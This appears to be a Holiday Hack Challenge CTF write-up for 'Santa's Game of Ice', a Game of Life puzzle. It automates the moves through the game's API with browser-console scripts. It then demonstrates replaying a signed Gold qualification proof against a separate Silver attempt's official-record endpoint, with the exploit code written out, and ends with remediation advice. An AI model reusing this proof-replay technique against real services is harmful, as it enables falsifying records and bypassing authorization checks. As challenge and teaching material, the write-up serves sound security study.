+++
title = "Santa's Game of Ice"
date = 2026-11-20T11:04:40+01:00
draft = true
weight = 4
description = 'Investigating Santa’s Game of Ice, automating the ice-field assignments, and replaying a signed Gold proof against a Silver attempt.'
summary = 'A signed Gold proof was accepted for a different attempt that had earned Silver. I used three JavaScript scripts to reproduce the performances and demonstrate the mismatch in Official Records.'
tags = ['HHC2026', 'JavaScript', 'Game of Life', 'API Security']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Chimney Scissorsticks](/characters/santas-game-of-ice-chimneyscissorsticks.png)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| 3/5 | Chimney Scissorsticks, in front of the pyramid, needs the Toyshop door cleared in Santa's Game of Ice, and has questions about the judges' records while you're at it. |

## NPC mission statement

> Welcome, welcome, to the rink! Chimney Scissorsticks, head judge, scorecards at the ready!
>
> Our first event: the ice from that pyramid has crept all the way over and sealed the Toyshop's front door. Rude choreography.
>
> First, a warm-up routine. Use Winter Magic and Frost Pulses to relight the Toyshop. Then the main event: clear the entrance.
>
> And now, a judge's confession. I've seen Silver performances show up as Gold in the Official Records. The scoreboard says one thing and the record book says another!
>
> Skate the routine, then show the panel exactly how a Silver becomes a Gold. We can't fix a scoring flaw nobody can demonstrate. Pay very close attention to instructions and each assignment’s objective details. They explain important things like how the pond’s water and ice respond to Winter Magic and Frost Pulses.
>
> Judges, raise your cards... it's a perfect ten for enthusiasm!

## Solution

Santa's Game of Ice is a browser-based implementation of Conway's Game of Life. The player can alter individual cells using *Winter Magic*, then advance the simulation with a *Frost Pulse*. There are two assignments: relight the Toyshop and clear the entrance without leaving the ice field in motion.

Chimney Scissorsticks also mentions something rather more interesting than the puzzle itself. According to the judge, some Silver performances have appeared as Gold in the Official Records. Clearing the entrance is therefore only part of the task. The objective is to demonstrate the discrepancy, not simply earn Gold.

I investigated the application's JavaScript and API, automated the required performances, and examined how the server recorded grades. The issue turned out to be a signed qualification proof that could be reused for a different attempt.

### Initial observations

![Santa's Game of Ice interface](/images/santas-game-of-ice-1.png)

The ice field follows the standard **B3/S23** rules of Conway's Game of Life. A dead cell becomes alive with three living neighbours, while a living cell survives with two or three. All other cells die. The board is finite, so cells outside its boundaries are considered dead.

A Frost Pulse advances the simulation by one generation. Winter Magic changes one permitted cell before that pulse. The player must satisfy the assignment's objective within its pulse and edit limits, while leaving a stable field:

$$
S_{t+1}=S_t
$$

The game also distinguishes between the actual *Activity* and the *Official Records*. That separation is important: the activity describes what happened on the ice, whereas the record book contains the grade the judges accepted.

The entrance assignment uses the following grading thresholds:

| Grade | Winter Magic Changes |
| --- | --- |
| Gold | 3 or fewer |
| Silver | 4–5 |

Both grades can represent a successful performance. The difference is the number of changes used to reach it.

### Investigation

#### Inspecting the application

I opened Developer Tools and examined the resources loaded by `https://santas-ice.2026.holidayhackchallenge.com`.

The application logic was in `/static/toyshop.bundle.js`. It was obfuscated, with generated function names and string lookups rather than descriptive identifiers. Rather than fully deobfuscate the bundle, I focused on the requests made when starting an attempt, sending a Frost Pulse, and recording a result.

The relevant API endpoints were:

| Method | Endpoint | Purpose |
| --- | --- | --- |
| GET | `/api/overview` | Assignments and progress |
| GET | `/api/attempts/{id}` | Current board, attempt state and records |
| POST | `/api/attempts/{id}/pulse` | Apply an optional edit and advance the board |
| POST | `/api/attempts/{id}/restart` | Start another attempt |
| POST | `/api/attempts/{id}/record-training` | Record the training result |
| POST | `/api/attempts/{id}/qualify` | Obtain a signed qualification proof |
| POST | `/api/attempts/{id}/official-record` | Submit a proof to Official Records |

A useful starting point was `/api/overview`:

```javascript
const overview = await (await fetch('/api/overview')).json();
console.table(overview.assignments);
```

The response contained the current attempt ID for each assignment. Using that ID, I could retrieve the full attempt state:

```javascript
const assignment = overview.assignments.find(
    a => a.assignment_key === 'clear-the-toyshop-entrance'
);

const state = await (
    await fetch(`/api/attempts/${assignment.latest_attempt_id}`)
).json();

console.log(state.attempt);
```

The response exposed the generation, revision, edit count, board fingerprint, objective checks, and the grade the attempt could earn. The board itself was **16 × 13 cells**, using a finite B3/S23 ruleset.

The `board_fingerprint` was particularly useful. The automation would only use a known move sequence if the initial board matched the configuration for which that sequence had been verified.

#### Sending Frost Pulses directly

The browser sends each Frost Pulse to `/api/attempts/{id}/pulse`. A cell edit is optional. For example:

```json
{
    "revision": 0,
    "edit": { "x": 5, "y": 8, "alive": true }
}
```

For a pulse without Winter Magic, the request only needs the revision:

```json
{ "revision": 1 }
```

State-changing requests also use the session's CSRF token. The server increments the attempt revision as the state changes, so replaying a fixed series of revision numbers is not reliable. My scripts fetch the updated state after each pulse and use its current revision for the next request.

The core loop is simple:

```javascript
for (const move of moves) {
    await api(`${base}/pulse`, {
        revision: state.attempt.revision,
        ...(move ? { edit: move } : {})
    });
    state = await api(base);
}
```

This avoids simulating mouse clicks and lets me inspect the server's interpretation of every move. It also means a successful result is not based solely on what the browser happens to display.

#### Finding repeatable sequences

The board and the ruleset provided enough information to evaluate sequences of edits against the stated objectives. The resulting sequences were verified against the live API and then incorporated into three scripts.

I am not claiming these scripts are general-purpose Game of Life solvers. They are **deterministic solutions for the specific initial boards** used in this challenge. They check the board fingerprint before making changes and stop if the state is unexpected.

The three runs serve different purposes: complete training, obtain a legitimate Gold record, and finally create a Silver performance whose official grade can be manipulated.

### Relight the Toyshop

The training assignment requires at least four lights in the designated Toyshop area and a stable field within seven Frost Pulses. Up to five Winter Magic Changes are permitted.

The following sequence worked in five pulses, using three changes:

| Pulse | Cell | Action |
| --- | --- | --- |
| 1 | `(5,8)` | Make alive |
| 2 | `(7,8)` | Make dead |
| 3 | `(4,4)` | Make alive |
| 4–5 | None | No edit |

The move list in `01-relight-toyshop.js` is:

```javascript
const moves = [
    { x: 5, y: 8, alive: true },
    { x: 7, y: 8, alive: false },
    { x: 4, y: 4, alive: true },
    null,
    null
];
```

After pulse five, the server reported four lights, a stable board, and `qualified: true`. Training is not automatically recorded by finishing the simulation; it requires a separate API call:

```javascript
await api(`${base}/record-training`, {
    revision: state.attempt.revision
});
```

The script then checked `/api/overview` and confirmed `training_recorded: true`. The entrance assignment was unlocked.

![Training recorded by the first script](/images/santas-game-of-ice-2.png)

### Clear the Toyshop Entrance – Gold

The second assignment requires the four cells blocking the Toyshop entrance to be dead, with the entire board settled within sixteen Frost Pulses. The protected cells are `(14,4)`, `(13,5)`, `(15,5)`, and `(14,6)`.

For Gold, I needed to achieve this with no more than three edits. The following sequence used only two:

| Pulse | Cell | Action |
| --- | --- | --- |
| 1 | `(6,5)` | Make alive |
| 2 | `(7,7)` | Make dead |
| 3–13 | None | No edit |

The complete move list in `02-clear-entrance-gold.js` was:

```javascript
const moves = [
    { x: 6, y: 5, alive: true },
    { x: 7, y: 7, alive: false },
    ...Array(11).fill(null)
];
```

After thirteen pulses, the API reported that the entrance was clear, the field was stable, and the assignment was qualified. It also returned `edits_used: 2` and `earnable_grade: 'Gold'`.

The script did not stop there. It requested a qualification proof and submitted that proof to Official Records:

```javascript
const qualified = await api(`${base}/qualify`, {
    revision: attempt.revision
});

await api(`${base}/official-record`, {
    revision: attempt.revision,
    proof: qualified.proof
});
```

A subsequent GET confirmed a Gold record associated with the same attempt ID. At this point, the result was legitimate: Gold activity, Gold proof, and Gold Official Record.

![Legitimate Gold performance and record](/images/santas-game-of-ice-3.png)

#### Examining the qualification proof

The two-step recording process caught my attention. The server first issues a signed `proof`, then accepts that value in a separate request to `/official-record`.

The proof was a signed, compressed value. Decoding its payload showed claims including the assignment, ruleset, objective outcome, intended purpose, and grade. A shortened representation of the relevant claims is:

```json
{
    "assignment": "clear-the-toyshop-entrance",
    "ruleset": "finite-b3-s23-v1",
    "objective_outcome": {
        "assignment_objective_met": true,
        "field_settled": true
    },
    "grade": "Gold",
    "purpose": "official-record-grade"
}
```

There was also issuance metadata, including an expiry and nonce. What I did **not** find in the decoded claims was an explicit attempt ID, attempt revision, or board-state hash.

That omission was interesting, although it did not prove a vulnerability on its own. The server might still have maintained a separate association between the proof and its issuing attempt.

The question was whether `/official-record` actually enforced that association.

#### Testing the replay hypothesis

I had a valid Gold record. To test whether its proof could be applied elsewhere, I needed an independent attempt that the server would classify as Silver.

I started a fresh entrance attempt and used the following moves:

| Pulse | Cell | Action |
| --- | --- | --- |
| 1 | `(6,5)` | Make alive |
| 2 | `(7,7)` | Make dead |
| 3 | `(3,4)` | Make dead |
| 4 | `(4,6)` | Make alive |
| 5–13 | None | No edit |

These are the same first two changes as the Gold sequence, followed by two additional edits. The final board was still stable and the entrance was clear, but the activity consumed four edits.

The server returned:

```text
Generation:      13
Edits used:       4
Entrance clear:   true
Field settled:    true
Qualified:        true
Earnable grade:   Silver
```

That confirmed the important precondition: this was a **real Silver performance**, not a Gold performance with a modified label in the browser.

The third script, `03-silver-to-gold.js`, then requested a fresh proof from the *earlier Gold attempt*:

```javascript
gold = await getAttempt(gold.attempt.id);

const qualified = await api(
    `${url(gold.attempt.id)}/qualify`,
    { revision: gold.attempt.revision }
);

const goldProof = qualified.proof;
```

Instead of submitting it against the Gold attempt, I sent it to the Silver attempt's Official Records endpoint:

```javascript
const submission = await api(
    `${url(silverId)}/official-record`,
    {
        revision: silver.attempt.revision,
        proof: goldProof
    }
);
```

This is the entire exploit. The request targets the Silver attempt and supplies its current revision, but carries a signed Gold proof issued for a different attempt. The proof was not edited, and its signature was not forged.

The server accepted the request.

#### Verifying the result

An accepted request is not sufficient evidence by itself. I fetched the Silver attempt again and checked both the actual grade and the corresponding Official Record.

The verification in the third script looks for a Gold record whose `target_attempt_id` is the Silver attempt:

```javascript
const verified = await getAttempt(silverId);

const matching = (verified.official_records || []).find(r =>
    r.target_attempt_id === silverId && r.grade === 'Gold'
);

if (!matching) {
    throw new Error('Gold was not recorded for the Silver attempt.');
}
```

The result was unambiguous:

```text
Actual grade:      Silver
Edits used:        4
Official grade:    Gold
Integrity status:  Workshop Integrity contradiction recorded
```

![Silver activity recorded as Gold in Official Records](/images/santas-game-of-ice-4.png)

The server's completion data also stated the basis for the result:

```text
Silver Activity and Gold Official Record for the same attempt
```

That is the evidence I was looking for. The discrepancy existed in the server's records, not just in the page's presentation.

### Why the proof replay worked

The observed behaviour demonstrates insufficient binding between a signed qualification proof and the attempt being recorded.

A valid proof was issued for Attempt A, which earned Gold. The server then accepted it in a recording request for Attempt B, which had independently earned Silver. The signature authenticated the proof's contents, but it did not prevent the proof from being used for the wrong attempt.

{{< mermaid >}}
sequenceDiagram
    participant B as Browser
    participant A as Game API
    participant R as Official Records

    Note over B,A: Attempt A - legitimate Gold
    B->>A: Complete entrance (2 edits)
    A-->>B: Earnable grade: Gold
    B->>A: POST /attempts/A/qualify
    A-->>B: Signed Gold proof
    B->>R: POST /attempts/A/official-record + proof
    R-->>B: Gold recorded for A

    Note over B,A: Attempt B - legitimate Silver
    B->>A: Complete entrance (4 edits)
    A-->>B: Earnable grade: Silver

    Note over B,R: Replay Gold proof for a different attempt
    B->>A: POST /attempts/A/qualify
    A-->>B: Fresh Gold proof
    B->>R: POST /attempts/B/official-record + Gold proof
    R-->>B: Gold recorded for B

    Note over A,R: Attempt B activity = Silver, record = Gold
{{< /mermaid >}}

The decoded payload did not expose an attempt-specific binding, and the endpoint accepted the cross-attempt submission. That is enough to establish the flaw's behaviour; it does not require assuming anything about the unseen backend implementation.

A correct implementation should validate that the proof belongs to the target attempt and the state that earned the grade, for example by binding it to the attempt ID, revision, and a digest of the qualified board. The recording endpoint must enforce those claims rather than merely accepting an otherwise valid signature.

The distinction is simple: **a proof can be authentic without being valid for the operation in which it is used**.

### Reproducing the solution

I separated the working implementation into three standalone browser-console scripts:

| Script | Action | Verified result |
| --- | --- | --- |
| `01-relight-toyshop.js` | Complete and record training | 3 edits, 5 pulses |
| `02-clear-entrance-gold.js` | Complete and record a legitimate Gold attempt | 2 edits, 13 pulses |
| `03-silver-to-gold.js` | Complete Silver, reuse a Gold proof, and check Official Records | 4 edits; Silver activity, Gold record |

They retrieve the current attempt IDs from the API, validate the starting board, submit pulses with the current revision, and inspect the server's results before continuing. The third script retains the earlier Gold attempt and creates a separate Silver attempt for the replay test.

Run them in order in the browser's Developer Tools. Start the training assignment before running the first script and the entrance assignment before running the second. The third script uses the existing Gold record and starts a separate attempt if necessary.

The complete scripts are available here:

- [01 – Relight the Toyshop](/resources/santas-game-of-ice/01-relight-toyshop.js)
- [02 – Clear the Toyshop Entrance: Gold](/resources/santas-game-of-ice/02-clear-entrance-gold.js)
- [03 – Silver to Gold: Proof Replay](/resources/santas-game-of-ice/03-silver-to-gold.js)

### Final result

The workshop registered the contradiction and reported `Challenge complete`. Initially, however, the HHC objective list did not reflect that status. Checking `/api/overview` showed:

```json
{
    "confirmation": "pending",
    "message": "Challenge completion is recorded and HHC confirmation is pending.",
    "poll": true
}
```

The missing step was the **Poll** button in the game. Using it triggered the HHC confirmation step and allowed the completion to be registered in the objective list. Repeating the puzzle was unnecessary.

The final result was a genuine Silver activity with an official Gold record attached to the same attempt. No proof forgery or client-side grade modification was required. The exploit was simply the reuse of a correctly signed proof in a context where it did not belong.

Chimney was right about the record book. The judges did not need a new scoring system. They needed to check whose scorecard they were accepting.

## Customer assessment

**Finding and impact.** A valid Gold proof was accepted against a different, Silver-performing attempt. The record contradicted the actual performance; no signature forgery was needed. The game's completion appeared before HHC confirmation, and the later Poll action was a separate verification step.

**Recommendation.** Bind every signed qualification proof to an attempt ID, player, board fingerprint, grade and expiry, then reject any replay or mismatch. Keep the official record and badge confirmation as separately visible states. A negative test should attach a Gold proof to a Silver attempt and confirm that neither the official record nor the badge upgrades.

## NPC closing words

> The judges have noticed a lot of practice laps! Remember, folks, the scoreboard is only the show.
>
> It's the record book that counts. Check what the judges wrote down, not what the crowd saw!
>
> And the crowd goes wild! The door is clear, the Toyshop is glowing, and you caught the records fibbing!
>
> The panel awards you... Gold. A real one. I checked the record book twice.
>
> Scores are official, records are honest, and the Zamboni elves are on standby. The pyramid keeps icing the rink, though. Encore performances may be required.
>
> Judges, a ruling from the bench: check the request that gets sent when a performance ends, not just what lights up on your screen.

## Hints

These hints were recorded in the game badge. Each title opens its original record.

**[Eyes on the Wire](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintSantaIce3)** · *From Chimney Scissorsticks*

> An intercepting proxy shows every request the game makes along the way. Attempts, activity, and official records may not all tell the same story.


**[Instant Replay](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintSantaIce2)** · *From Chimney Scissorsticks*

> Records can be re-checked after the fact. Think about everything that happens between a performance and its final entry, and which parts of that trip you control.


**[Scoreboard vs. Record Book](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintSantaIce1)** · *From Chimney Scissorsticks*

> What your screen shows and what the Workshop records aren't always the same thing. Keep an eye on both.
